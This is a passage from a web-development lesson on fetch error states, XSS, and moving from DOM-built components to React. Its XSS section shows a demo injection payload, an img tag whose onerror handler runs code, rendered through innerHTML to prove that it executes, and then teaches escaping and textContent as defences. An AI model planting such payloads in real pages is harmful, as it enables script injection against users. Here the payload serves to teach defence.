<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Force a 404</span><span class="lz-d">Add <code>?ds=khong-co.json</code> to the address. The page reports an error and the list is empty.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Force broken and empty JSON</span><span class="lz-d"><code>?ds=02-hong.json</code> (a trailing comma and a key without quotes) and <code>?ds=02-rong.json</code> (an empty array <code>[]</code>).</span></div>
</div>
<p>Real Chrome gave these results for the four openings (the four "states" every data-loading page has to handle):</p>
<div class="out">=== 02-fetch.html (200) ===
DOM&gt; #trang-thai = Đã tải 5 việc.
DOM&gt; số &lt;li&gt; = 5
DOM&gt; li đầu = ✅ Vẽ wireframe trang chủ — Minh</div>
<div class="out">=== 02-fetch.html?ds=khong-co.json (404) ===
console&gt; (trình duyệt) Failed to load resource: the server responded with a status of 404 (Not Found)
DOM&gt; #trang-thai = Không tải được: HTTP 404
DOM&gt; số &lt;li&gt; = 0
DOM&gt; li đầu = (không có)</div>
<div class="out">=== 02-fetch.html?ds=02-hong.json (JSON hỏng) ===
DOM&gt; #trang-thai = Không tải được: Expected double-quoted property name in JSON at position 59 (line 2 column 58)
DOM&gt; số &lt;li&gt; = 0
DOM&gt; li đầu = (không có)</div>
<div class="out">=== 02-fetch.html?ds=02-rong.json (mảng rỗng) ===
DOM&gt; #trang-thai = Chưa có việc nào.
DOM&gt; số &lt;li&gt; = 0
DOM&gt; li đầu = (không có)</div>
<p>Notice the broken-JSON message: the browser points to the exact position ("position 59", "line 2 column 58") and the kind of error ("Expected double-quoted property name"). The wording of the message <strong>differs between browsers</strong>, but the meaning is the same. The table below lists the four UI states, which you will meet again unchanged in React:</p>
<table>
<thead><tr><th>State</th><th>When</th><th>What to show</th></tr></thead>
<tbody>
<tr><td>Loading</td><td>After calling <code>fetch</code>, before the result arrives</td><td>A "loading…" text or a skeleton</td></tr>
<tr><td>Error</td><td>Network down, 404/500, broken JSON</td><td>A friendly message plus a retry button; do not show raw technical text to customers</td></tr>
<tr><td>Empty</td><td>Success but the array has length 0</td><td>"Nothing here yet" — <strong>different</strong> from an error</td></tr>
<tr><td>Success</td><td>The array has items</td><td>Draw the list</td></tr>
</tbody>
</table>

<h4>Three ways fetch "fails" — and only one makes the promise reject</h4>
<p>This is the most commonly confused piece of knowledge. I built a real server in Node (port 18702) and called fetch against it in five situations. The code:</p>
<pre><code class="language-javascript">await new Promise((xong) =&gt; may.listen(18702, "127.0.0.1", xong));
const goc = "http://127.0.0.1:18702";

<span class="tok-comment">// success</span>
let res = await fetch(goc + "/viec.json");
console.log("1) status:", res.status, "| ok:", res.ok, "| content-type:", res.headers.get("content-type"));
const ds = await res.json();
console.log("   JSON → mảng:", Array.isArray(ds), "| số phần tử:", ds.length, "| tieuDe đầu:", ds[0].tieuDe);

<span class="tok-comment">// 404: fetch does NOT throw</span>
res = await fetch(goc + "/khong-co.json");
console.log("2) status:", res.status, "| ok:", res.ok, "&lt;- promise vẫn thành công! phải tự kiểm res.ok");

<span class="tok-comment">// broken JSON: the error is in res.json()</span>
res = await fetch(goc + "/hong.json");
console.log("3) status:", res.status, "| ok:", res.ok, "&lt;- server nói OK, nhưng nội dung hỏng");
try { await res.json(); } catch (loi) { console.log("   res.json() ném:", loi.name); }

<span class="tok-comment">// network down: nobody listens on this port</span>
try { await fetch("http://127.0.0.1:18799/viec.json"); } catch (loi) { console.log("4) fetch bị reject:", loi.name + ": " + loi.message); }

<span class="tok-comment">// a small reusable helper</span>
async function layJson(url) {
  const r = await fetch(url);
  if (!r.ok) throw new Error("HTTP " + r.status + " khi gọi " + url);
  return r.json();
}
for (const duong of ["/viec.json", "/khong-co.json", "/hong.json"]) {
  try { const d = await layJson(goc + duong); console.log("5)", duong, "→ OK,", d.length, "phần tử"); }
  catch (loi) { console.log("5)", duong, "→ lỗi:", loi.name === "Error" ? loi.message : loi.name); }
}

may.close();</code></pre>
<div class="out">1) status: 200 | ok: true | content-type: application/json; charset=utf-8
   JSON → mảng: true | số phần tử: 5 | tieuDe đầu: Vẽ wireframe trang chủ
2) status: 404 | ok: false &lt;- promise vẫn thành công! phải tự kiểm res.ok
3) status: 200 | ok: true &lt;- server nói OK, nhưng nội dung hỏng
   res.json() ném: SyntaxError
4) fetch bị reject: TypeError: fetch failed
5) /viec.json → OK, 5 phần tử
5) /khong-co.json → lỗi: HTTP 404 khi gọi http://127.0.0.1:18702/khong-co.json
5) /hong.json → lỗi: SyntaxError</div>
<table>
<thead><tr><th>Situation</th><th>The <code>fetch</code> promise</th><th>Sign</th></tr></thead>
<tbody>
<tr><td>Network down, server not running, blocked</td><td><strong>Rejected</strong> (<code>TypeError</code>; the <code>message</code> text depends on the browser)</td><td>Falls into <code>catch</code></td></tr>
<tr><td>Server answers 404 / 500</td><td><strong>Still succeeds</strong></td><td><code>res.ok === false</code>, <code>res.status === 404</code></td></tr>
<tr><td>Server says 200 but the body is not valid JSON</td><td>fetch succeeds; <code>res.json()</code> rejects</td><td><code>SyntaxError</code></td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Trap — expecting a 404 to land in <code>catch</code>.</strong> It does not: in HTTP terms, "the server was able to answer" is already a success for <code>fetch</code>, even when the answer is "not found". Forget <code>if (!res.ok)</code> and the page carries on, <code>res.json()</code> reads the body of the error page, and you draw a garbage list or hit a confusing error on another line. Rule: <strong>after every fetch, check <code>res.ok</code> before reading the body</strong>. At home and at work, wrap it in a reusable function (like <code>layJson</code> in step 5 of the Node code above; on page 02 the same helper is called <code>taiViec</code>).</p></div>
<div class="callout warn">When your page <strong>calls a different origin</strong> (for example a page on <code>localhost:5500</code> calling an API at <code>api.example.com</code>), the browser lets you read the result only if that server allows it with CORS headers (Cross-Origin Resource Sharing). That is the job of the <strong>server side</strong>, not of <code>fetch</code>. In this lesson everything shares one origin, so you have not met it yet; you will meet it in the SWP391 project when the front end and back end run on two ports. Learn more in <a href="/courses/web-foundations/learn?lessonSlug=wf-6-4-headers-json">web-foundations lesson 6.4</a>.</div>

<h4>The attacker's corner: data from the server can also be malicious code</h4>
<p>In <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">lesson 3.7</a> you learned that <code>innerHTML</code> is dangerous when the string comes from a user. With fetch the danger widens: <strong>any text that comes from outside your code</strong> (a username someone typed, a comment, a product name chosen by a seller) may have been written by an attacker. This kind of attack is <strong>XSS</strong> (Cross-Site Scripting — injecting code into a page). A famous case: in 2005, <strong>Samy Kamkar</strong> wrote a snippet and placed it in a profile on the social network <strong>MySpace</strong>; anyone who viewed that profile had their own profile infected and spreading it further, very fast (usually called "the Samy worm"). The root cause: a page displayed user content without filtering it.</p>
<p>Let us reproduce it in small form in the browser. The file <code>02-doc.json</code> has a second task whose title is a broken <code>&lt;img&gt;</code> tag with an <code>onerror</code> handler (code that runs when the image fails). The page <code>02b-xss.html</code> draws the same data in two ways:</p>
<pre><code class="language-javascript"><span class="tok-comment">// SAME data, two ways to draw it: innerHTML (dangerous) vs textContent (safe)</span>
const cach = new URLSearchParams(location.search).get("cach") ?? "an-toan";
const res = await fetch("02-doc.json");
const dsViec = await res.json();
const ul = document.getElementById("ds");

for (const v of dsViec) {
  const li = document.createElement("li");
  if (cach === "nguy-hiem") {
    li.innerHTML = "&lt;strong&gt;" + v.tieuDe + "&lt;/strong&gt; — " + v.nguoiLam; <span class="tok-comment">// ⛔ outside text goes into HTML</span>
  } else {
    li.textContent = v.tieuDe + " — " + v.nguoiLam;                       <span class="tok-comment">// ✅ always text, never code</span>
  }
  ul.append(li);
}</code></pre>
<div class="out">=== 02b-xss.html (textContent) ===
DOM&gt; số &lt;img&gt; trong trang = 0
DOM&gt; chữ trong li 2 = &lt;img src=x onerror="console.log('mã lạ đã chạy!')"&gt; — Kẻ xấu</div>
<div class="out">=== 02b-xss.html?cach=nguy-hiem (innerHTML) ===
console&gt; (trình duyệt) Failed to load resource: the server responded with a status of 404 (Not Found)
console&gt; mã lạ đã chạy!
DOM&gt; số &lt;img&gt; trong trang = 1
DOM&gt; chữ trong li 2 =  — Kẻ xấu</div>
<p>With <code>textContent</code>: no <code>&lt;img&gt;</code> element is created, and the line shows verbatim. With <code>innerHTML</code>: a <strong>real</strong> <code>&lt;img&gt;</code> appears, and the console line proves the attacker's code ran inside your page (in real life it would steal cookies or send data away instead of writing a log line). Note: a <code>&lt;script&gt;</code> tag inserted through <code>innerHTML</code> is <strong>not</strong> run by the browser; that is why attackers use tags like <code>&lt;img onerror&gt;</code>. "I blocked the word script" is not a defence.</p>
<p>What <code>textContent</code> does for you is "escaping special characters". See it with a small function:</p>
<pre><code class="language-javascript"><span class="tok-comment">// why you must NOT put foreign strings into innerHTML: look at the HTML string that gets built</span>
const tieuDe = &#96;&lt;img src=x onerror="console.log('mã lạ đã chạy!')"&gt;&#96;; <span class="tok-comment">// data from a server/user</span>

<span class="tok-comment">// way 1 (dangerous): concatenate, then assign innerHTML</span>
const chuoiHtml = "&lt;li&gt;&lt;strong&gt;" + tieuDe + "&lt;/strong&gt;&lt;/li&gt;";
console.log("ghép chuỗi  →", chuoiHtml);

<span class="tok-comment">// way 2: escape special characters — this is what textContent does for you</span>
function thoatHtml(s) {
  return s.replaceAll("&amp;", "&amp;amp;").replaceAll("&lt;", "&amp;lt;").replaceAll("&gt;", "&amp;gt;").replaceAll('"', "&amp;quot;").replaceAll("'", "&amp;#39;");
}
console.log("đã thoát     →", "&lt;li&gt;&lt;strong&gt;" + thoatHtml(tieuDe) + "&lt;/strong&gt;&lt;/li&gt;");

<span class="tok-comment">// why does replacing &amp; FIRST matter?</span>
const saiThuTu = "&lt;b&gt;".replaceAll("&lt;", "&amp;lt;").replaceAll("&amp;", "&amp;amp;");
console.log("thay &amp; sau   →", saiThuTu, "&lt;- bị thoát đôi: trang sẽ hiện nguyên chữ &amp;lt;b&gt;"); <span class="tok-comment">// double-escaped: the page would show the raw text &amp;lt;b&gt;</span></code></pre>
<div class="out">ghép chuỗi  → &lt;li&gt;&lt;strong&gt;&lt;img src=x onerror="console.log('mã lạ đã chạy!')"&gt;&lt;/strong&gt;&lt;/li&gt;
đã thoát     → &lt;li&gt;&lt;strong&gt;&amp;lt;img src=x onerror=&amp;quot;console.log(&amp;#39;mã lạ đã chạy!&amp;#39;)&amp;quot;&amp;gt;&lt;/strong&gt;&lt;/li&gt;
thay &amp; sau   → &amp;amp;lt;b&gt; &lt;- bị thoát đôi: trang sẽ hiện nguyên chữ &amp;lt;b&gt;</div>
<div class="callout danger"><strong>Defences:</strong> (1) default to <code>textContent</code> / <code>createElement</code>; (2) if you truly must show HTML written by users (a post editor), filter it with a dedicated library (for example DOMPurify), never with your own regex; (3) React does (1) for you when you write <code>{viec.tieuDe}</code> in JSX; to insert raw HTML you must type <code>dangerouslySetInnerHTML</code> — the name itself is the warning.</div>

<h3>3. Repeated DOM code: why we need a "component"</h3>
<p>Now the main question of the lesson. Situation: a page has <strong>three lists</strong> — team tasks, members, documents. Each is "a row with a tick plus a name". You already know how to build a list, so you do as in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">lesson 3.7</a> — and copy:</p>
<pre><code class="language-html">    <span class="tok-comment">// List 1 ----</span>
    const ul1 = document.getElementById("ds-viec");
    for (const v of viec) {
      const li = document.createElement("li");
      li.textContent = (v.xong ? "✅ " : "⬜ ") + v.tieuDe;
      ul1.append(li);
    }

    <span class="tok-comment">// List 2: copied from above, variable names changed ----</span>
    const ul2 = document.getElementById("ds-thanh-vien");
    for (const v of thanhVien) {
      const li = document.createElement("li");
      li.textContent = (v.xong ? "✅ " : "⬜ ") + v.tieuDe;
      ul2.append(li);
    }

    <span class="tok-comment">// List 3: copied again ----</span>
    const ul3 = document.getElementById("ds-tai-lieu");
    for (const v of taiLieu) {
      const li = document.createElement("li");
      li.textContent = (v.xong ? "✅ " : "⬜ ") + v.tieuDe;
      ul3.append(li);
    }</code></pre>
<div class="out">=== 03-lap-ma.html ===
DOM&gt; số &lt;li&gt; mỗi danh sách = 2, 3, 1
DOM&gt; li đầu danh sách 1 = ⬜ Viết CSS responsive</div>
<p>It works. But the next day the lecturer says: "when ticked, strike the text through". You must open three places. The day after: "add the assignee's name" — three places again. Let us count by machine how many places "build one <code>&lt;li&gt;</code> row", compared with the version gathered into one function (next part):</p>
<div class="out">03 chép tay ba lần     | chỗ dựng &lt;li&gt;: 3
04 một hàm ViecItem    | chỗ dựng &lt;li&gt;: 1</div>
<p><strong>Code repetition</strong> is not just "wordy". It has two concrete harms: <strong>forgetting to edit one copy</strong> (like the <code>dinhDangGia</code> story of the SWP391 team) and <strong>copies slowly drifting apart</strong> (copy 2 gets an extra line, copy 3 does not). The familiar cure is to <strong>gather it into a function</strong> — that is a "component" in its crudest form.</p>
<h4>Step 1 — gather into a function: data in, element out</h4>
<p>An easy rule: <strong>one repeated piece of UI = one function that takes data and returns an element</strong>. I start the function name with a capital letter (<code>ViecItem</code>) — a habit that becomes a <strong>rule</strong> in React.</p>
<pre><code class="language-javascript"><span class="tok-comment">// a crude "component": data in, element out</span>
function ViecItem(viec, khiDoi) {
  const li = document.createElement("li");
  if (viec.xong) li.classList.add("xong");

  const o = document.createElement("input");
  o.type = "checkbox";
  o.checked = viec.xong;
  o.addEventListener("change", () =&gt; khiDoi(viec.id));

  const ten = document.createElement("span");
  ten.className = "tieu-de";
  ten.textContent = " " + viec.tieuDe + " — " + viec.nguoiLam;

  const ghiChu = document.createElement("input");
  ghiChu.className = "ghi-chu";
  ghiChu.placeholder = "ghi chú…";

  li.append(o, ten, ghiChu);
  return li;
}

function DanhSach(dsViec, khiDoi) {
  const ul = document.createElement("ul");
  for (const v of dsViec) ul.append(ViecItem(v, khiDoi)); <span class="tok-comment">// reuse one function for every row</span>
  return ul;
}</code></pre>
<p>The rest of the file keeps the <strong>state</strong> (data that changes over time — here the array <code>dsViec</code>) and has the <code>ve()</code> function:</p>
<pre><code class="language-javascript"><span class="tok-comment">// state + draw ----</span>
let dsViec = await (await fetch("02-viec.json")).json();
const goc = document.getElementById("goc");
const dem = document.getElementById("dem");

function doiTrangThai(id) {
  dsViec = dsViec.map((v) =&gt; (v.id === id ? { ...v, xong: !v.xong } : v)); <span class="tok-comment">// no in-place edit: make a new copy</span>
  ve();
}

function ve() {
  goc.replaceChildren(DanhSach(dsViec, doiTrangThai)); <span class="tok-comment">// throw the old tree away, build a new one</span>
  dem.textContent = &#96;Xong &#36;{dsViec.filter((v) =&gt; v.xong).length}/&#36;{dsViec.length}&#96;;
}

ve();</code></pre>
<p>Two changes deserve a close look. One: <code>ViecItem</code> has only <strong>one</strong> place that builds an <code>&lt;li&gt;</code> — edit once and every list follows. Two: the mental model moves from "edit the page to match" to <strong>"the UI is a function of the data"</strong>: you have <code>dsViec</code>, you call <code>ve()</code>, the UI comes out. To change the UI, change the data and call <code>ve()</code> again. Notice that <code>doiTrangThai</code> does not edit the old element but <strong>makes a new array</strong> with <code>map</code> and <code>{ ...v, xong: !v.xong }</code> (copy the object, then change one property) — a habit React requires.</p>
<h4>"UI = function of data", seen through a toy model</h4>
<p>To make the idea obvious, I drop the DOM and let functions return HTML text, then compare two states by each row's <strong>identity (id)</strong> to learn which rows must be touched. This is a <strong>toy model</strong> to see the idea; real React is far more sophisticated (see <a href="/courses/react/learn?lessonSlug=rx-11-1-virtual-dom">react lesson 11.1</a>).</p>
<pre><code class="language-javascript">function renderViec(v) {
  return &#96;&lt;li&gt;&#36;{v.xong ? "✅" : "⬜"} &#36;{v.tieuDe}&lt;/li&gt;&#96;;
}
function renderDanhSach(ds) {
  return &#96;&lt;ul&gt;&#92;n&#36;{ds.map((v) =&gt; "  " + renderViec(v)).join("&#92;n")}&#92;n&lt;/ul&gt;&#96;;
}</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// compare by key (id) to know what to touch: the idea behind "reconciliation"</span>
function soSanh(cu, moi) {
  const viecCu = new Map(cu.map((v) =&gt; [v.id, v]));
  const viecMoi = new Map(moi.map((v) =&gt; [v.id, v]));
  const buoc = [];
  for (const [id, v] of viecMoi) {
    if (!viecCu.has(id)) buoc.push(&#96;THÊM  dòng id=&#36;{id}&#96;);
    else if (renderViec(viecCu.get(id)) !== renderViec(v)) buoc.push(&#96;SỬA   dòng id=&#36;{id}&#96;);
  }
  for (const id of viecCu.keys()) if (!viecMoi.has(id)) buoc.push(&#96;XOÁ   dòng id=&#36;{id}&#96;);
  return buoc;
}
console.log("--- chỉ phải đụng vào những dòng này ---");
console.log(soSanh(truoc, sau).join("&#92;n"));</code></pre>
<div class="out">--- giao diện từ state TRƯỚC ---
&lt;ul&gt;
  &lt;li&gt;✅ Vẽ wireframe&lt;/li&gt;
  &lt;li&gt;⬜ Viết CSS&lt;/li&gt;
  &lt;li&gt;⬜ Kiểm form&lt;/li&gt;
&lt;/ul&gt;
--- giao diện từ state SAU ---
&lt;ul&gt;
  &lt;li&gt;✅ Vẽ wireframe&lt;/li&gt;
  &lt;li&gt;✅ Viết CSS&lt;/li&gt;
  &lt;li&gt;⬜ Đưa lên GitHub Pages&lt;/li&gt;
&lt;/ul&gt;
--- chỉ phải đụng vào những dòng này ---
SỬA   dòng id=2
THÊM  dòng id=4
XOÁ   dòng id=3</div>
<p>Same data → same UI (a "pure" function: it depends on nothing but its input). And thanks to each row's <code>id</code>, we know row 2 <strong>changed</strong>, row 4 was <strong>added</strong>, row 3 was <strong>removed</strong>, instead of rebuilding everything. The <code>id</code> here plays the role of <code>key</code> in React.</p>
<h4>Step 2 — redrawing the whole list, and its price</h4>
<p>In <code>04-thanh-phan.js</code>, <code>ve()</code> calls <code>replaceChildren</code>: <strong>throw the whole old tree away and build a new one</strong>. Simple, but try it: type a note in the note box of row 1, then tick the checkbox of row 3. Real Chrome gives:</p>
<div class="out">=== 04-thanh-phan.html (vẽ lại cả danh sách) ===
DOM&gt; #dem lúc đầu = Xong 2/5
DOM&gt; ô ghi chú dòng 1 sau khi gõ = "nhớ gửi file"
DOM&gt; #dem sau khi tick dòng 3 = Xong 3/5
DOM&gt; ô ghi chú dòng 1 sau khi tick = ""  &lt;- chữ đã mất</div>
<p>The count "2/5 → 3/5" is right, but <strong>the text you typed in another row is gone</strong>, because the old note box was thrown away and a new empty one was built. (Likewise: the cursor jumps, a scrolled list jumps back to the top, a running animation is cut.) With plain DOM you have two ways out: <strong>(a)</strong> edit only the element that changed (tracking by hand which row matches which element — more code, easy to get out of sync), or <strong>(b)</strong> let a library do it. Option (b) is what React provides: you describe the UI from the data as above, and React <strong>compares the new tree with the old tree and changes only what differs</strong>, so an element that did not change (same type, same <code>key</code>) is kept, including text the user was typing in a box whose value React does not manage.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — editing data in place and expecting the UI to update itself.</strong> Writing <code>v.xong = !v.xong</code> on the old array and passing <strong>the same array</strong> to React makes React see "it is still that array" and <strong>not redraw</strong>. Always create a new version (<code>map</code>, <code>filter</code>, <code>{ ...v }</code>, <code>[...ds, moi]</code>) like <code>doiTrangThai</code> above. Start practising now.</p></div>

<h3>4. The same list: plain DOM and React, read side by side</h3>
<p>Here is a task list <strong>identical</strong> to page 04, written in React. A note first: <strong>this lesson does not run React</strong>. The honest reason: JSX (HTML-like syntax inside JavaScript) is not understood by the browser, it needs a build tool (such as Vite) to compile it, and it needs two npm packages, <code>react</code> and <code>react-dom</code>. Setting up that project is the first lesson of FER202 (and of the course <a href="/courses/react/learn?lessonSlug=rx-0-1-cai-dat">react lesson 0.1</a>). For now you only need to <strong>read and understand</strong>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// the SAME task list written in React (to READ and compare, not run in this lesson)</span>
import { useEffect, useState } from "react";

<span class="tok-comment">// a "component" = a function that returns JSX</span>
function ViecItem({ viec, khiDoi }) {
  return (
    &lt;li className={viec.xong ? "xong" : ""}&gt;
      &lt;input type="checkbox" checked={viec.xong} onChange={() =&gt; khiDoi(viec.id)} /&gt;
      &lt;span className="tieu-de"&gt; {viec.tieuDe} — {viec.nguoiLam}&lt;/span&gt;
      &lt;input className="ghi-chu" placeholder="ghi chú…" /&gt;
    &lt;/li&gt;
  );
}

export default function ViecList() {
  const [dsViec, setDsViec] = useState([]);          <span class="tok-comment">// state: data that changes over time</span>
  const [trangThai, setTrangThai] = useState("dang-tai");

  useEffect(() =&gt; {                                   <span class="tok-comment">// runs after the first paint</span>
    fetch("/02-viec.json")
      .then((res) =&gt; {
        if (!res.ok) throw new Error("HTTP " + res.status);
        return res.json();
      })
      .then((du) =&gt; { setDsViec(du); setTrangThai("xong"); })
      .catch(() =&gt; setTrangThai("loi"));
  }, []);

  function doiTrangThai(id) {
    setDsViec(dsViec.map((v) =&gt; (v.id === id ? { ...v, xong: !v.xong } : v)));
  }

  if (trangThai === "dang-tai") return &lt;p&gt;Đang tải…&lt;/p&gt;;
  if (trangThai === "loi") return &lt;p&gt;Không tải được.&lt;/p&gt;;
  if (dsViec.length === 0) return &lt;p&gt;Chưa có việc nào.&lt;/p&gt;; <span class="tok-comment">// empty</span>

  return (
    &lt;&gt;
      &lt;p&gt;Xong {dsViec.filter((v) =&gt; v.xong).length}/{dsViec.length}&lt;/p&gt;
      &lt;ul&gt;
        {dsViec.map((v) =&gt; (
          <span class="tok-comment">// key: the row's stable identity</span>
          &lt;ViecItem key={v.id} viec={v} khiDoi={doiTrangThai} /&gt;
        ))}
      &lt;/ul&gt;
    &lt;/&gt;
  );
}</code></pre>
<p>The entry point of the application (one line that mounts the root component into the page's <code>#goc</code> tag):</p>
<pre><code class="language-javascript"><span class="tok-comment">// entry point: mount the root component into #goc</span>
import { createRoot } from "react-dom/client";
import ViecList from "./05-ViecList.jsx";

createRoot(document.getElementById("goc")).render(&lt;ViecList /&gt;);</code></pre>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">A function = a component</div><div class="lz-nsub"><code>function ViecItem({ viec, khiDoi })</code> takes data (called <strong>props</strong>) and returns UI as JSX. Exactly like <code>ViecItem(viec, khiDoi)</code> in the DOM version. <strong>The name must start with a capital letter</strong>, otherwise JSX treats it as an HTML tag.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">JSX replaces <code>createElement</code></div><div class="lz-nsub">You write the UI "like HTML" instead of four or five lines of <code>createElement/append</code>. Text inside <code>{…}</code> is a JavaScript expression and React <strong>escapes it automatically</strong> (as safe as <code>textContent</code>). <code>class</code> is written <code>className</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle"><code>useState</code> replaces <code>let dsViec</code></div><div class="lz-nsub"><code>const [dsViec, setDsViec] = useState([])</code>: the current value plus a function to change it. Calling <code>setDsViec(new array)</code> makes React <strong>call the component function again</strong> to build the new UI — the job of your <code>ve()</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle"><code>useEffect</code> + <code>fetch</code></div><div class="lz-nsub">Side work (a network call) goes in <code>useEffect</code>, <strong>after</strong> the UI first appears; the empty array <code>[]</code> means "do it once". In the DOM version that was the top-level <code>await fetch</code> in the module. The <code>.then/.catch</code> is the fetch you learned in section 2.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle"><code>map</code> + <code>key</code> replace the <code>for</code> loop</div><div class="lz-nsub"><code>dsViec.map(v =&gt; &lt;ViecItem key={v.id} … /&gt;)</code>. <code>key</code> is the row's stable identity, exactly the role of <code>id</code> in the toy model: thanks to it React knows which row is which when the array changes.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">The four states are still there</div><div class="lz-nsub">The three <code>if … return …</code> lines before the main render are the "loading", "error" and "empty" (<code>dsViec.length === 0</code>) of section 2; what remains is "has data". Nothing new in idea, only a different way of writing.</div></div></div>
</div>
<table>
<thead><tr><th>Job</th><th>Plain DOM (page 04)</th><th>React (<code>05-ViecList.jsx</code>)</th></tr></thead>
<tbody>
<tr><td>One row of UI</td><td>A function that returns an element, calling <code>createElement</code> yourself</td><td>A function that returns JSX</td></tr>
<tr><td>Data that changes</td><td><code>let dsViec</code> + calling <code>ve()</code> yourself</td><td><code>useState</code>; calling <code>setDsViec</code> makes React redraw</td></tr>
<tr><td>Updating the UI</td><td>Throw the old tree away, build a new one (<code>replaceChildren</code>)</td><td>Compare the new tree with the old, change only what differs</td></tr>
<tr><td>Handling events</td><td><code>addEventListener("change", …)</code></td><td><code>onChange={…}</code> right in the JSX</td></tr>
<tr><td>Loading data</td><td>Top-level <code>await fetch(…)</code></td><td><code>fetch</code> inside <code>useEffect</code></td></tr>
<tr><td>XSS safety when showing text</td><td>You must remember <code>textContent</code></td><td>Escaped by default inside <code>{…}</code></td></tr>
<tr><td>Splitting files</td><td>ES modules (<code>import</code>/<code>export</code>)</td><td>Also ES modules, unchanged</td></tr>
<tr><td>Running in the browser</td><td>Opens directly</td><td>Needs a build tool to compile JSX</td></tr>
</tbody>
</table>
<p>Look at the last rows and the first rows of the table: <strong>modules, fetch, JSON, <code>map</code>, <code>filter</code>, events all stay the same.</strong> What is really new in React is: components are an official rule, <code>state</code> triggers redrawing, and comparing to change as little as possible. After this lesson you already own most of the foundation; FER202 teaches the rest. How React suggests you think about a UI (sketch it, split it into components, decide what is state) is covered in <a href="/courses/react/learn?lessonSlug=rx-1-4-chia-nho">react lesson 1.4</a> and <a href="/courses/react/learn?lessonSlug=rx-1-3-danh-sach">lesson 1.3 on lists and keys</a>.</p>

<h3>5. The road ahead: FER202 and the react course</h3>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Finish WED201c (TE + PE)</div><div class="lz-nsub">Be solid on HTML, CSS, DOM, events, forms. The part that will certainly be examined is here, not in this lesson.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Strengthen asynchronous JavaScript + modules</div><div class="lz-nsub">The <a href="/courses/web-foundations">web-foundations</a> course, chapter 5 (event loop, Promise, async/await, fetch, ES modules).</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">FER202 — Front-End Web Development with React</div><div class="lz-nsub">The next Academy subject: <a href="/academy/courses/front-end-web-development-with-react">open the FER202 subject</a>.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">The react course (in depth, from zero)</div><div class="lz-nsub">Start with <a href="/courses/react/learn?lessonSlug=rx-1-1-component">lesson 1.1 components</a> and <a href="/courses/react/learn?lessonSlug=rx-1-3-danh-sach">1.3 lists and keys</a>; data loading: <a href="/courses/react/learn?lessonSlug=rx-6-1-fetch">lesson 6.1 fetch in an effect</a>; deeper still: <a href="/courses/react/learn?lessonSlug=rx-11-2-key-identity">lesson 11.2 key and identity</a>. Whole course: <a href="/courses/react">React</a>.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Next.js, then OJT</div><div class="lz-nsub">The framework built on React that this site uses: <a href="/courses/nextjs">Next.js</a>.</div></div></div>
</div>
<p><strong>A "self-check" table before FER202</strong> — you should be able to do each row without looking at notes:</p>
<table>
<thead><tr><th>You should be able to</th><th>Learn/review where</th></tr></thead>
<tbody>
<tr><td>Build a list from an array of objects with <code>map</code>/a loop</td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-6-ham-mang-vong-lap">lesson 3.6</a>, <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">3.7</a></td></tr>
<tr><td>Write and use arrow functions, destructuring <code>{ viec, khiDoi }</code></td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-6-ham-mang-vong-lap">lesson 3.6</a></td></tr>
<tr><td>Handle events with <code>addEventListener</code></td><td><a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-8-su-kien">lesson 3.8</a></td></tr>
<tr><td>Split code with <code>import</code>/<code>export</code>, read module errors</td><td>section 1 of this lesson</td></tr>
<tr><td>Use <code>fetch</code>, check <code>res.ok</code>, handle four states</td><td>section 2 of this lesson</td></tr>
<tr><td>Make a copy instead of editing in place (<code>map</code>, <code>...</code>)</td><td>section 3 of this lesson</td></tr>
</tbody>
</table>

<h3>Advanced: dynamic import, import maps, build tools, and the risk of loading outside code</h3>
<p>Three pieces of "beyond-the-syllabus" knowledge that working developers meet early.</p>
<p><strong>Import on demand (dynamic import).</strong> <code>import()</code> is written like a function call and returns a Promise, so you load a module only when really needed (for example when the user clicks to open a heavy chart panel). Illustration (not run in this lesson):</p>
<pre><code class="language-javascript"><span class="tok-comment">// import on demand (illustration, NOT run in this lesson)</span>
const nut = document.getElementById("nut-bieu-do");

nut.addEventListener("click", async () =&gt; {
  <span class="tok-comment">// bieu-do.js is fetched only when the user clicks</span>
  const { veBieuDo } = await import("./bieu-do.js");
  veBieuDo(document.getElementById("khung"));
});</code></pre>
<p><strong>Why does <code>import { useState } from "react"</code> work in a React project while <code>import … from "01-dinh-dang.js"</code> failed in section 1?</strong> Because a React project has a <strong>build tool</strong> (such as Vite) in the middle: it sees the bare name <code>"react"</code>, looks it up in the <code>node_modules</code> folder that npm filled, and bundles everything into files the browser understands. A bare browser has no idea where "react" is. The browser also has a feature called an <strong>import map</strong> (declared in a <code>&lt;script type="importmap"&gt;</code> tag that maps bare names to addresses) — useful for small pages that do not want a build step; see MDN (link at the end of the lesson) for details.</p>
